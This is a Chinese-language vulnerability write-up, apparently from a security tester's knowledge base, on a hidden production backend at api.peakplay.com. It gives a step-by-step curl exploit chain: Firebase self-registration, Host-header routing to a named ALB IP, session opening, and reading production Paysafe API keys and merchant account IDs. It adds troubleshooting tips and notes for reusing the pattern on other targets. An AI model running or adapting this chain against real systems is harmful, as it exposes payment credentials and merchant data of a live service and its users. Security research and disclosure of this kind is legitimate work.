# api.peakplay.com（隐藏生产后端）：自注册玩家会话读取 Paysafe 生产支付/出金配置

## 影响定性（medium）
- 无需邀请码、审核、KYC、邮箱验证：目标自有 Firebase 项目开放 email/password signUp，匿名者即可造出真实玩家身份并取得生产后端 Bearer 会话（isUserVerified=false 仍可读配置）。
- 仅凭该低权限玩家会话，两个玩家侧配置接口直接下发标称生产（isTest=false）的 Paysafe apiKey 与 4 个商户 accountId（card / payByBank / skrill / applePay）；/player/payment/config 还把玩家 UUID 作为 externalId 回显。
- 该 vhost 无公开 DNS 记录、SNI=api.peakplay.com 握手失败、前端 bundle 从不请求它，只能靠 Host 头路由到达（与 play.peakplay.com 同一 ALB）。
- 按 medium 定级的理由：apiKey 是否为可公开的 publishable/client key 未验证（不应向 paysafe.com 生产域发请求），故按「生产支付配置泄露 + 低权限可达」计，不直接升级为密钥滥用。

## 前置条件
1. 知道隐藏后端所在 ALB 的 IP（本例 44.206.54.23；api.peakplay.com 不解析，直连该域名 SNI 失败）。
2. 目标自有 Firebase 项目允许 email/password signUp（本例无 reCAPTCHA/App Check 阻拦）。
3. 每个请求都要带浏览器 UA（curl 默认 UA 被 ALB 403）+ `Site-Domain: <前端域>` 头。
4. WEB_API_KEY 可从 GET /session/authconfig（未授权）或前端 config.json 获得（见知识库同目标另外两条）。

## 五步复现链（curl，域名/IP 换成目标对应值）

### ① Firebase 邮箱 signUp 造身份
```
POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<WEB_API_KEY>
Content-Type: application/json

{"email":"<随机邮箱>","password":"<强口令>","returnSecureToken":true}
```
→ 200 identitytoolkit#SignupNewUserResponse，取 idToken（email_verified=false 即可）。

### ② 在隐藏生产后端注册玩家
```
curl -sk -X POST 'https://play.peakplay.com/player/account/register' \
  --resolve play.peakplay.com:443:44.206.54.23 \
  -A '<浏览器UA>' \
  -H 'Host: api.peakplay.com' \
  -H 'Site-Domain: play.peakplay.com' \
  -H 'Content-Type: application/json' \
  -d '{"authKey":"<idToken>","name":"QA Tester 6139","attribution":{"raw":{"url":"https://play.peakplay.com/","referrer":"","userAgent":"<浏览器UA>"}}}'
```
→ 201 {"accountCreated":true}
坑：body 缺 `attribution.raw.url` → 500 REGISTER_FAILED。

### ③ 开会话拿 sessionToken
```
curl -sk -X POST 'https://play.peakplay.com/player/session/open' \
  --resolve play.peakplay.com:443:44.206.54.23 \
  -A '<浏览器UA>' -H 'Host: api.peakplay.com' -H 'Site-Domain: play.peakplay.com' \
  -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player","attribution":{"raw":{"url":"https://play.peakplay.com/"}}}'
```
→ 200 {"sessionToken":"eyJ…","refreshToken":"eyJ…"}

### ④ 读出金（disbursement）配置
```
curl -sk 'https://play.peakplay.com/player/disbursement/config' \
  --resolve play.peakplay.com:443:44.206.54.23 \
  -A '<浏览器UA>' -H 'Host: api.peakplay.com' -H 'Site-Domain: play.peakplay.com' \
  -H 'Authorization: Bearer <sessionToken>'
```
→ 200 {"providerConfigs":[{"code":"Paysafe","isTest":false,"apiKey":"T1QtMzQxOTkyOkItcDEtMC02NzU4NjZmNC0wLTMw…<REDACTED>","paymentMethodConfig":{"card":{"accountId":"1003063402"},"payByBank":{"accountId":"1003065172"},"skrill":{"accountId":"1003384744"}}}]}

### ⑤ 读入金（payment）配置（同密钥 + 玩家 UUID）
同头同会话 GET /player/payment/config
→ 200 {"config":[{"code":"Paysafe","apiKey":"T1QtMzQxOTkyOm…<REDACTED>","isTest":false,"paymentMethodConfig":{…,"applePay":{"accountId":"1003170552"}},"externalId":"<玩家UUID>"}]}

## 判据（同时满足才算成立）
- 200 + JSON 含 code=Paysafe 且 isTest=false；
- apiKey 为 base64，解码形如 `QT-<商户号>:B-p1-…`（本例前缀 QT-341992:B-p1-，完整值已脱敏）；
- paymentMethodConfig 内 4 个数字 accountId（本例 card 1003063402 / payByBank 1003065172 / skrill 1003384744 / applePay 1003170552）；
- 两个接口返回的 apiKey 前缀一致（同一密钥出入金双面下发）。

## 失败时的常见原因
- 直接 curl https://api.peakplay.com → DNS 不解析 / SNI 握手失败：必须 `--resolve <任一可解析前端域>:443:<ALB_IP>` 且 `Host: api.peakplay.com`。
- curl 默认 UA → ALB 403：换浏览器 UA。
- 缺 Site-Domain 头 → 路由失败/404。
- ②步 500 REGISTER_FAILED → body 缺 attribution.raw.url。
- ④/⑤步 401/403 → Authorization 用的是 /player/session/open 返回的 sessionToken，不是 Firebase idToken；或 token 过期。
- Firebase signUp 报 EMAIL_EXISTS → 换随机邮箱；报操作不允许 → 该项目关了注册门（本例未关）。

## 复用要点（换目标）
- 模式 =「Host 头路由的隐藏生产后端 + Firebase 自助注册 + 玩家侧配置接口下发支付商密钥」。换目标改：域名、ALB IP、Site-Domain；WEB_API_KEY 从 /session/authconfig 或前端 config.json 取。
- 拿到密钥后不要向支付商生产域发验证请求（会触碰真实支付面）；按「配置泄露」定性收尾即可，影响判级时注明 publishable 与否未验证。